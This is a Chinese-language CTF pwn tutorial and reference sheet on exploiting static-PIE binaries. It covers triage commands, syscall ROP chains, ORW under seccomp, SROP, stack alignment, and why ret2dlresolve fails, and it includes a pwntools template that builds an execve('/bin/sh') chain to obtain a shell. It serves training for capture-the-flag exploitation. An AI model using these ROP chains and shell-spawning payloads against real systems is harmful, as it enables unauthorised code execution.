---
title: "CTF Pwn - 静态 PIE 与 ret2syscall/ret2dlresolve"
categories: ["pwn"]
topics:
  - "static-pie 的 ELF 形态与基址计算"
  - "syscall gadget 链与寄存器约定"
  - "/bin/sh、bss 与可写内存定位"
  - "ret2dlresolve 在静态 PIE 下的不适用与替代"
  - "栈对齐（movaps）与常见失败分支"
signals:
  - "file 输出 'ELF 64-bit LSB pie executable ... statically linked'"
  - "ldd 输出 'not a dynamic executable' 或 'statically linked'"
  - "readelf -h 显示 Type: DYN，但 readelf -l 没有 INTERP 段"
  - "readelf -r 只有 R_X86_64_RELATIVE，没有 JUMP_SLOT"
  - "gdb 的 info proc mappings 里没有 libc.so.6 映射"
  - "objdump 里出现成片的 'syscall' 指令"
  - "崩溃点停在 do_system 的 movaps 指令上"
load_when: "目标是静态链接的 PIE 程序、没有 libc 可泄露，需要用 syscall 链或判断 ret2dlresolve 是否可用时加载本文"
---

# CTF Pwn - 静态 PIE 与 ret2syscall/ret2dlresolve

> **适用版本**：glibc 2.27–2.41 的 `-static-pie` 产物（`_dl_relocate_static_pie` 自 2.27 参与启动）；Linux 4.x–6.x 的 ET_DYN 装载与 ASLR
> **最后更新**：2026-12-13
> **覆盖**：static-pie 判定与基址、syscall 链构造、/bin/sh 与 bss 定位、ret2dlresolve 适配、栈对齐与失败分支
> **参考**：ELF gABI、syscall(2)/execve(2)/mprotect(2)、binutils ld 文档、pwntools ROP 文档、binfmt_elf.c

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读信号

- `file ./pwn` 出现 "pie executable" + "statically linked" → 静态 PIE，没有 libc.so，所有代码都在二进制里。
- `ldd ./pwn` 报 "not a dynamic executable" → 确认无动态依赖，ret2libc 那套彻底不可用。
- `readelf -h` 是 `DYN` 但 `readelf -l` 无 `INTERP` → 静态 PIE；有 `INTERP` 才是普通 PIE。
- `readelf -r` 只有 `R_X86_64_RELATIVE` → 没有惰性绑定，ret2dlresolve 没有落点。
- `nm ./pwn | grep ' T system'` 为空 → 静态链接只抽取被引用的目标文件，`system` 未必在。
- `objdump -d ./pwn | grep -c syscall` 很大 → glibc 的 syscall wrapper 全被链入，gadget 资源丰富。
- gdb `info proc mappings` 只有一段 ELF 映射 → 没有 libc，任何 "libc 偏移" 都是幻想。
- 溢出后 `ret` 到某个地址立刻 SIGSEGV，且 `rip` 形如 `0x5555...` → 用了未加基址的偏移当地址。
- 崩溃在 `do_system+...` 的 `movaps %xmm0,0x40(%rsp)` → 栈对齐问题，不是 gadget 错。
- 二进制里搜得到 `/bin/sh` → 说明 `system`/`popen` 被链入，可以直接调；搜不到就得自己写字符串。

### 决策分叉

- 看到 INTERP 缺失 → 放弃 ret2libc，走 syscall 链或 in-binary 函数。
- 看到可泄露的指针（`write` 回显、格式化串） → 先算基址，再拼绝对地址链。
- 看到无泄露且只有一次输入 → 用 partial overwrite 改返回地址低 2 字节。
- 看到 `pop rdx` 缺失 → 找 `__libc_csu_init` 或 `pop rdx; pop rbx; ret` 一类复合 gadget。
- 看到 seccomp 只放行 read/write/open → 拼 ORW，不要浪费一次机会试 execve。
- 看到 `.rela.plt` 不存在 → 明确放弃 ret2dlresolve，改用 syscall 链。
- 看到 `system` 符号存在且能算基址 → 直接 `pop rdi; ret` + `system`，比 syscall 链短。

### 补测清单（命中即止）

1. `readelf -hW ./pwn | grep Type`，再 `readelf -lW ./pwn | grep -E 'INTERP|LOAD'`。
2. `readelf -rW ./pwn | awk '{print $3}' | sort | uniq -c`，看是否只有 RELATIVE。
3. `python3 -c "from pwn import *;e=ELF('./pwn');print(e.get_section_by_name('.rela.plt'))"`，输出 `None` 即无 dlresolve 条件。
4. `ROPgadget --binary ./pwn --only 'pop|ret' | grep -E 'pop rdi ; ret|pop rsi ; ret|pop rdx ; ret'`。
5. `strings -a -t x ./pwn | grep -E '/bin/sh|/bin/cat'`，确认字符串偏移。
6. `readelf -SW ./pwn | grep -E '\.bss|\.data'`，拿可写段偏移；`seccomp-tools dump ./pwn` 看沙箱。

## 核心知识点

### static-pie 的 ELF 形态与基址

- `-static-pie` 产出 `ET_DYN`，但没有 `PT_INTERP`：内核直接映射，不加载 `ld-linux`，启动时由二进制内的 `_dl_relocate_static_pie` 自己处理 `R_X86_64_RELATIVE`。
- 内核在 `load_elf_binary` 里对 ET_DYN 取 `ELF_ET_DYN_BASE`（x86_64 为 0x555555554000）再加 `arch_mmap_rnd()`，所以基址页对齐、低 12 位恒为 0x000。
- 普通 PIE 的基址由 ld.so 决定，静态 PIE 的基址由内核决定；两者都可被 `personality(ADDR_NO_RANDOMIZE)` 或 `setarch -R` 关掉随机化。
- 所有符号值、段地址、gadget 偏移都是相对基址的；`ELF.address = base` 之后 pwntools 的 `elf.symbols[...]`、`elf.bss()`、`elf.search()` 才返回绝对地址。
- `readelf -h` 的 `Entry point address` 在 ET_DYN 里是偏移，不是运行地址；不要直接拿它当跳转目标。
- 静态 PIE 通常没有 `.got.plt`，只有一个 `.got` 存放 RELATIVE 重定位结果；因此不存在"改 GOT 劫持"这条常规路线。
- 体积通常 700KB–1MB（链入了被引用的 libc 对象），`ROPgadget` 全量扫描会慢，按 `--only` 过滤。
- `system`、`execve` 这类函数**只有被引用时**才会从 `libc.a` 抽进二进制；`nm` 里没有就是没有，不要按"静态 glibc 一定有"假设。
- `/bin/sh` 字符串同理：只有 `do_system`/`popen` 链入时才存在，搜不到就必须自己 `read` 进 bss。
- 判断基址是否已知的最快方式：gdb `info proc mappings` 看第一段 ELF 的起始地址，再与 `readelf -s` 的符号值相减。

```bash
readelf -hW ./pwn | grep -E 'Type|Entry'
readelf -lW ./pwn | grep -E 'INTERP|LOAD'
readelf -rW ./pwn | head -20
nm ./pwn | grep -E ' T (system|execve|read|write)$'
```

### gadget 资源与 syscall 链构造

- 静态 glibc 把 `read`/`write`/`open` 的 wrapper 都链了进来，每个 wrapper 里都有 `mov eax, SYS_xxx; syscall; cmp rax, -0xfff; jae ...`，因此 `syscall` 指令几乎必然存在。
- `syscall; ret` 不一定连续，可以用 `syscall` 后面跟 `cmp/jae` 再 `ret` 的形态；只要执行流最终 `ret`，链就能继续。
- x86_64 编号：`read 0`、`write 1`、`open 2`、`close 3`、`mmap 9`、`mprotect 10`、`rt_sigreturn 15`、`execve 59`、`exit_group 231`。
- i386 编号：`read 3`、`write 4`、`open 5`、`execve 11`、`mprotect 125`、`mmap2 192`，入口是 `int 0x80`。
- x86_64 上不能用 `int 0x80` 打 PIE 地址：32 位系统调用只接受 4GB 以内的指针，而 PIE 基址在 0x5555... 以上。
- `execve` 允许 `argv = NULL`（Linux 内核接受），但为了兼容性可以传 `argv = [binsh, 0]`；`envp` 传 NULL 即可。
- `syscall` 指令会破坏 `rcx`（返回地址）与 `r11`（rflags），链里不要依赖这两个寄存器。
- 需要写字符串时，先用 `read(0, bss, 0x100)` 把 `/bin/sh\0` 读进去，再 `execve(bss, 0, 0)`；bss 地址必须 `base + elf.bss()`。
- `pop rdx; ret` 稀缺时，用 `pop rdx; pop rbx; ret` 或 `pop rdx; pop r12; ret`，多弹一个占位值即可。
- 没有 `pop rax` 时可用 `xor eax, eax; ret` 之类清零，但要注意清零后无法直接设 59，通常还是能找到 `pop rax`。
- 若链太长导致栈不够，把链搬到 bss 并用 `leave; ret` 或 `pop rsp; ret` 迁移。

```python
from pwn import *
context.arch = 'amd64'
base  = 0x555555554000            # 泄露得到的真实基址
binsh = base + next(elf.search(b'/bin/sh\x00'))
rop   = ROP(elf)                  # elf.address 已设为 base
chain  = p64(rop.find_gadget(['pop rax', 'ret']).address) + p64(59)
chain += p64(rop.find_gadget(['pop rdi', 'ret']).address) + p64(binsh)
chain += p64(rop.find_gadget(['pop rsi', 'ret']).address) + p64(0)
chain += p64(rop.find_gadget(['pop rdx', 'ret']).address) + p64(0)
chain += p64(next(elf.search(asm('syscall; ret'))))
```

### /bin/sh、bss 与可写内存

- 优先在二进制里搜 `/bin/sh`：`next(elf.search(b'/bin/sh\x00'))` 返回偏移，加基址即可用；这是最短路径。
- 搜不到就 `read` 进可写段：`.bss` 通常够大，`elf.bss()` 返回其起始偏移（设置了 `elf.address` 后返回绝对地址）。
- `.bss` 可能被 `--gc-sections` 缩得很小，改写前用 `readelf -SW` 确认 size ≥ 0x100。
- 也可以写到栈上：先泄露栈地址，再把字符串 `read` 到栈；缺点是多一次交互。
- 若必须 `mprotect` 改段权限再执行 shellcode：地址要页对齐（0x1000），长度传 0x1000，`prot` 传 7。
- 只读段（`.rodata`）里现成的字符串只能读不能改写，`/bin/sh` 若在 `.rodata` 反而最安全，不会被后续写入破坏。
- `execve` 的 path 参数必须以 `\x00` 结尾；用 `read` 读入时记得在末尾补 0。
- 如果 bss 地址里有 `\x0a`（换行），`read` 型输入没问题，`gets` 型输入会截断，需换地址。
- ORW 时 `open` 的 flags 传 0（`O_RDONLY`），`mode` 传 0 即可；`openat` 需要多一个 `AT_FDCWD = -100`。
- 在 seccomp 环境下先 `seccomp-tools dump` 确认允许的 syscall 集合，再决定是否需要 `openat`。

| 场景 | 判据 | 动作 |
|---|---|---|
| 有 `/bin/sh` 且 `system` 有符号 | `nm` 两者都命中 | `pop rdi` + `system`，最短链 |
| 有 `/bin/sh` 无 `system` | 只有字符串 | 用 `execve` syscall 链，rdi 直接指该串 |
| 无 `/bin/sh` | `elf.search` 返回空 | `read` 写入 bss，再 `execve` |
| 有 seccomp | `seccomp-tools` 显示仅 read/write/open | 拼 ORW，禁止 execve |
| 无 `pop rdx` | gadget 搜索为空 | 用复合 gadget 或 `__libc_csu_init` |

### ret2dlresolve 在 static-pie 下为何不成立

- ret2dlresolve 的三要素是：可控的 `.rela.plt` 索引、`.plt` 里的 `jmp [got]` 桩、以及 ld.so 提供的 `_dl_runtime_resolve`。
- 静态 PIE 没有 `PT_INTERP`，进程映像里没有 ld.so，`_dl_runtime_resolve` 根本不存在；`_dl_relocate_static_pie` 只处理 RELATIVE，不做符号解析。
- `readelf -rW ./pwn` 只有 `R_X86_64_RELATIVE`，没有 `R_X86_64_JUMP_SLOT`，说明链接器根本没生成 PLT 重定位表。
- 因此 `Ret2dlresolvePayload` 在静态 PIE 上会直接失败：`elf.get_section_by_name('.rela.plt')` 返回 `None`，pwntools 抛异常。
- "适配"的正确含义不是硬套，而是换等价能力：直接调二进制内已有的 `system`/`execve`，或用 syscall 链。
- 若目标是 **静态非 PIE**（ET_EXEC），基址固定，`system`/`execve` 的绝对地址在编译时就定了，比 ret2dlresolve 简单得多。
- 若目标其实是"动态链接但缺 libc"（`ldd` 报错是因为找不到库），用 `patchelf --set-interpreter` 修好后 ret2dlresolve 仍然可用——先分清这两种情况。
- 判断方法：`readelf -dW ./pwn | grep NEEDED`，有 NEEDED 就是动态；没有且无 INTERP 才是静态。
- 少数"静态 PIE + 保留 `.rela.plt`"的构建（链接脚本手工保留段）也没有解析器，照样不成立。
- 因此本主题下 ret2dlresolve 的结论是：**先查表，不成立就换 syscall 链**，不要在静态题上浪费调试时间。

```bash
# 三条命令即可判定 ret2dlresolve 是否可用
readelf -lW ./pwn | grep -q INTERP && echo "dynamic (has INTERP)" || echo "no interpreter"
readelf -rW ./pwn | grep -q JUMP_SLOT && echo "has plt relocs" || echo "no plt relocs"
readelf -dW ./pwn | grep -q NEEDED && echo "has NEEDED" || echo "no NEEDED"
```

### 栈对齐（movaps）与寄存器副作用

- x86-64 SysV 约定：函数入口处 `rsp % 16 == 8`（因为 `call` 压入了 8 字节返回地址），进入函数体后编译器按这个前提安排 `movaps`。
- 从溢出点 `ret` 进入 gadget 时 `rsp` 取决于 payload 布局；如果最终进入 `system` 时 `rsp % 16 == 0`，`do_system` 里的 `movaps %xmm0,0x40(%rsp)` 会对齐失败，SIGSEGV。
- 判定：崩溃地址落在 `do_system+...` 且反汇编就是 `movaps`；`info registers rsp` 看 `rsp & 0xf` 是否为 0。
- 修法：在链首加一个单独的 `ret` gadget，使后续所有地址整体后移 8 字节，翻转对齐；或者删掉一个多余的 `pop`。
- 纯 syscall 链不要求 16 字节对齐（`syscall` 不碰 SSE），但如果 `read`/`write` 走的是 glibc wrapper 内部实现，仍可能踩到 `movaps`。
- `execve` 成功后不返回，失败会返回 `rax = -errno`；调试时在 `syscall` 后下断点看 `rax` 判断失败原因。
- `SigreturnFrame` 路线要求 `rsp` 指向 frame 且 frame 内容全为绝对地址，静态 PIE 下必须先有基址。
- 链里出现 `\x00` 字节是正常的（地址高位就是 0x00），但输入函数必须是 `read` 而不是 `strcpy`。

### 无泄露时的可行路线

- 首选 partial overwrite：只改返回地址低 2 字节，跳回 `main` 或某个能再次 `read` 的调用点，换取第二次交互。
- 若目标 gadget 与原返回地址在同一 0x1000 页内，低 12 位不变，2 字节覆盖是确定性的；跨页则要额外猜高 4 位（16 分之一）。
- 第二条路：利用程序自身的"二次读"把栈上已有的绝对地址当参数打印出来（例如覆盖返回到 `write` 调用前的寄存器已就绪的位置），这需要精确核对崩溃瞬间的寄存器。
- 第三条路：寻找 `pop rsp; ret` / `leave; ret` 把栈迁到 bss，再用 `read` 重新读入一条链；但链里的地址仍需要基址，除非整条链都是相对跳转。
- 若二进制不是真 PIE（ET_EXEC 静态），无泄露也能直接打，所有地址都是编译期常量。
- 判断"是否真的无泄露"：`objdump -d` 看有没有 `write`/`puts` 调用带可控长度；`strings` 看有没有 `%p`、`%s` 类格式串。
- 最后手段：把 `main` 的返回地址覆盖成 `_start`，重新走一遍初始化，观察是否能借此获得可预测的布局（多数情况下无收益，慎用）。

## 攻击链与解题流程

### Step 1 确认 static-pie 与保护组合

**目的**：先把"有没有 libc、有没有 PIE、能不能 dlresolve"三件事钉死。
**命令**：`file ./pwn; pwn checksec ./pwn; readelf -hW ./pwn | grep Type; readelf -lW ./pwn | grep INTERP; readelf -rW ./pwn | head`。
**失败分支**：若发现 INTERP 存在，说明是普通 PIE，转 ret2libc；若 `readelf` 报错，改用 `objdump -p` 看 `NEEDED`。

### Step 2 找溢出点与偏移

**目的**：确定覆盖到 saved RIP 的字节数，以及可用 gadget 的偏移集合。
**命令**：`pwn cyclic 0x200` 发送后 `pwn cyclic -l $pc`；`ROPgadget --binary ./pwn --only 'pop|ret|syscall' > gadgets.txt`；`nm ./pwn | grep -E ' main$| system$| execve$'`。
**失败分支**：有 canary 时先泄露或爆破（见 fork 篇）；偏移不稳定时检查输入函数是否 `strcpy` 截断。

### Step 3 取基址或改用 partial overwrite

**目的**：让链里的每个地址都变成真实运行地址，或在不取基址的前提下换控制流。
**命令**：泄露后 `base = leaked - elf.symbols['main']`；无泄露时 `payload = flat({off: p16((base + target) & 0xffff)})`，其中 base 由返回地址所在函数反推。
**失败分支**：低 2 字节含 `\x00` 且输入被截断 → 换更大偏移的 gadget；跨 0x1000 页 → 遍历 16 个高半字节。

### Step 4 构造 syscall/ORW 链

**目的**：把寄存器按 syscall 约定摆好，并保证链能连续执行到 `syscall`。
**命令**：`ROP(elf).call('execve', [binsh, 0, 0])` 生成链后 `print(rop.dump())`；无 `pop rdx` 时手工拼 `pop rdx; pop rbx; ret`。
**失败分支**：`ROP` 抛 "Couldn't find gadget" → 换 `pop rdx; pop r12; ret` 或 `__libc_csu_init`；链太长 → 迁移到 bss。

### Step 5 触发并验证结果

**目的**：确认拿到的是可用 shell 或 flag，而不是"看起来没崩"。
**命令**：`p.sendline(b'echo PWNED')` 后 `p.recvrepeat(1)`；ORW 时 `p.recvuntil(b'flag{')`；`gdb` 里在 `syscall` 上下断点看 `rax`。
**失败分支**：`rax = -14`（EFAULT）→ 指针无效；`rax = -2`（ENOENT）→ 路径字符串错；`movaps` 崩 → 加 `ret` 对齐。

## 常见变体与绕过

- **静态非 PIE（ET_EXEC）**：基址固定，`system`/`execve` 地址是常量；判据是 `readelf -h` 的 Type 为 EXEC。
- **static-pie + 泄露**：`write`/格式化串给出一个指针；判据是泄露值落在 `0x5555...` 附近且低 12 位为 0。
- **static-pie + partial overwrite**：只改低 2 字节；判据是同一进程内重复触发时崩溃地址完全一致。
- **纯 syscall ORW**：seccomp 只放行 read/write/open；判据是 execve 返回 `-EPERM` 且进程存活。
- **mprotect + shellcode**：把 bss 或栈改成 rwx 后跳 shellcode；判据是 `mprotect` 返回 0 后再执行不再 SIGSEGV。
- **SROP（rt_sigreturn=15）**：伪造 sigframe 一次性设置全部寄存器；判据是 `syscall` 后 `rax` 变成 frame 里的 `rax`。
- **ret2csu**：`__libc_csu_init` 的 `pop rbx/rbp/r12-r15` + `call [r15+rbx*8]`；判据是 `objdump` 里能找到 0x5b/0x5d/0x41 0x5c 序列。
- **in-binary `system`**：静态链入了 `do_system`；判据是 `nm` 有 `T system` 且 `strings` 有 `/bin/sh`。
- **`execve` wrapper 直调**：不手搓 syscall，直接 `pop rdi; ret` 到 `execve@binary`；判据是 `nm` 有 `T execve`。
- **32 位 static-pie（i386）**：参数走栈、`int 0x80`、编号不同；判据是 `file` 显示 32-bit 且 gadget 里有 `int 0x80`。

## 工具与脚本模板

- `file ./pwn` / `pwn checksec ./pwn`：先定性，避免在动态题上套静态思路。
- `readelf -hW/-lW/-rW/-dW/-SW ./pwn`：类型、段、重定位、依赖、节偏移一次看全。
- `ldd ./pwn`：输出 "not a dynamic executable" 即静态。
- `nm ./pwn | grep -E ' T (system|execve|read|write|mprotect)$'`：确认哪些 libc 函数被链入。
- `ROPgadget --binary ./pwn --only 'pop|ret|syscall' --depth 6`：静态二进制必须限深，否则很慢。
- `ropper --file ./pwn --search 'pop rdx; ret'`：补 ROPgadget 找不到的复合 gadget。
- `strings -a -t x ./pwn | grep -E '/bin/sh|/bin/cat|flag'`：字符串偏移直接可用。
- `objdump -d -M intel ./pwn | grep -n 'syscall'`：定位 syscall 指令地址。
- `gdb -q ./pwn -ex 'set disassembly-flavor intel' -ex 'info proc mappings'`：看映射与基址。
- `seccomp-tools dump ./pwn`：确认沙箱允许的 syscall 集合。
- `python3 -c "from pwn import *;e=ELF('./pwn');print(hex(e.bss()), e.get_section_by_name('.rela.plt'))"`：bss 与 dlresolve 条件。
- `patchelf --print-interpreter ./pwn`：确认是否真的没有解释器。
- `pwninit --no-template`：仅用于纠正常规 PIE 的 interpreter 路径，静态题用不上。
- `setarch $(uname -m) -R ./pwn`：本地固定基址，验证偏移计算。

```python
#!/usr/bin/env python3
# pip install pwntools；静态 PIE + 泄露后的 execve('/bin/sh',0,0)
from pwn import *
context.arch = 'amd64'
context.log_level = 'debug'

elf = ELF('./pwn')
p = process('./pwn')

OFFSET = 0x48                       # 用 cyclic 量出来
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address
pop_rsi = rop.find_gadget(['pop rsi', 'ret']).address
pop_rdx = rop.find_gadget(['pop rdx', 'ret']).address
syscall = next(elf.search(asm('syscall; ret')))

# 1) 泄露一个返回地址，算基址
p.recvuntil(b'leak: ')
leak = int(p.recvline().strip(), 16)
base = leak - 0x11a9                # 0x11a9 = 泄露点相对 main 的偏移
elf.address = base
binsh = base + next(elf.search(b'/bin/sh\x00'))

# 2) 对齐：进入 syscall 前 rsp%16 必须为 8，否则先垫一个 ret
chain  = p64(pop_rdi) + p64(binsh)
chain += p64(pop_rsi) + p64(0)
chain += p64(pop_rdx) + p64(0)
chain += p64(rop.find_gadget(['pop rax', 'ret']).address) + p64(59)
chain += p64(syscall)

p.send(b'A' * OFFSET + chain)
p.sendline(b'echo PWNED; id')
p.interactive()
```

## 易错点与验证

| 现象 | 原因 | 对策 |
|---|---|---|
| 跳到 `0x5555...` 直接 SIGSEGV | 把 ELF 偏移当地址用 | 所有地址 `base + offset`，确认 `elf.address` 已设 |
| `system` 崩在 `movaps` | 进入函数时 `rsp % 16 == 0` | 链首补一个 `ret`，或增减一个 pop |
| `Ret2dlresolvePayload` 抛 `NoneType` | 静态 PIE 无 `.rela.plt` | 换 syscall 链或 in-binary 函数 |
| `execve` 返回 `-14`（EFAULT） | rdi/rsi 指向无效内存 | 打印指针值，确认落在可读段 |
| `execve` 返回 `-2`（ENOENT） | 路径字符串没写全或没 `\x00` | 用 `read` 重写并补 0，打印 `x/s` 核对 |
| 链执行到一半 SIGILL | `syscall` 后接的不是 `ret` 而是 `cmp` | 选 `syscall; ret` 或让它走到 `ret` |
| 输入被截断在 `\x0a` | 用了 `gets`/`fgets` 型输入 | 换 `read` 接口，或避开含 0x0a 的地址 |
| `pop rdx` 找不到 | 该 gadget 在静态构建里被合并 | 用 `pop rdx; pop rbx; ret` 或 ret2csu |

- 验证：`info proc mappings` 只有一段 ELF 映射，且 `readelf -l` 无 INTERP，才算静态 PIE 判定成立。
- 验证：`readelf -r` 全部是 RELATIVE 且 `.rela.plt` 为 `None`，才算 ret2dlresolve 不可用。
- 验证：`base = leak - offset` 之后 `elf.address` 处能反汇编出合法指令，才算基址正确。
- 验证：在 `syscall` 前 `rax == 59` 且 `rdi` 指向 `"/bin/sh"`，才算参数摆对。
- 验证：成功必须能执行 `echo PWNED` 并收到回显，仅"没有崩溃"不算拿到 shell。

## 进阶方向

- 研究 `_dl_relocate_static_pie` 的重定位表处理，评估能否通过改写 `.rela.dyn` 目标获得有限写原语（只读段，实际不可写）。
- 构造无泄露的自迁移 ROP：用 `pop rax` 取栈上的 `base+off`，配合算术 gadget 现算基址，再写回链中。
- 在静态 PIE 上实现 SROP：核对 `SigreturnFrame` 各字段与内核 `rt_sigframe` 布局（`uc_flags`、`uc_stack`、`mcontext`）的对应关系。
- 对比 `execve` 与 `execveat` 在 seccomp 过滤器下的放行差异，构造只允许 `openat` 时的绕行链。
- 测量静态 PIE 中 `system`/`popen` 的链入条件（`--gc-sections`、`-ffunction-sections`），建立"符号是否存在"的判据表。
- 研究 `mprotect` 对 `PROT_EXEC` 的最小页粒度与 `pkey`/`PROT_MTE` 等新机制对 shellcode 路线的影响。

## 参考来源

- ELF gABI 重定位章节（RELATIVE/JUMP_SLOT 语义）：https://refspecs.linuxfoundation.org/elf/gabi4+/ch4.reloc.html （访问于 2026-12-13）
- syscall(2) 手册（各架构 syscall 表与 ABI）：https://man7.org/linux/man-pages/man2/syscall.2.html （访问于 2026-12-13）
- execve(2) 手册（argv/envp 与返回值）：https://man7.org/linux/man-pages/man2/execve.2.html （访问于 2026-12-13）
- mprotect(2) 手册（页对齐与 PROT 标志）：https://man7.org/linux/man-pages/man2/mprotect.2.html （访问于 2026-12-13）
- GNU ld 选项文档（`-static-pie`/`-static` 差异）：https://sourceware.org/binutils/docs/ld/Options.html （访问于 2026-12-13）
- Linux `fs/binfmt_elf.c`（ET_DYN 装载与 `ELF_ET_DYN_BASE`）：https://elixir.bootlin.com/linux/latest/source/fs/binfmt_elf.c （访问于 2026-12-13）
- pwntools ROP 文档（`ROP`/`SigreturnFrame`）：https://docs.pwntools.com/en/stable/rop/rop.html （访问于 2026-12-13）
- ROPgadget 项目仓库（`--only`/`--depth` 用法）：https://github.com/JonathanSalwan/ROPgadget （访问于 2026-12-13）
- pwntools 项目仓库（`ELF.search`/`flat` 行为）：https://github.com/Gallopsled/pwntools （访问于 2026-12-13）
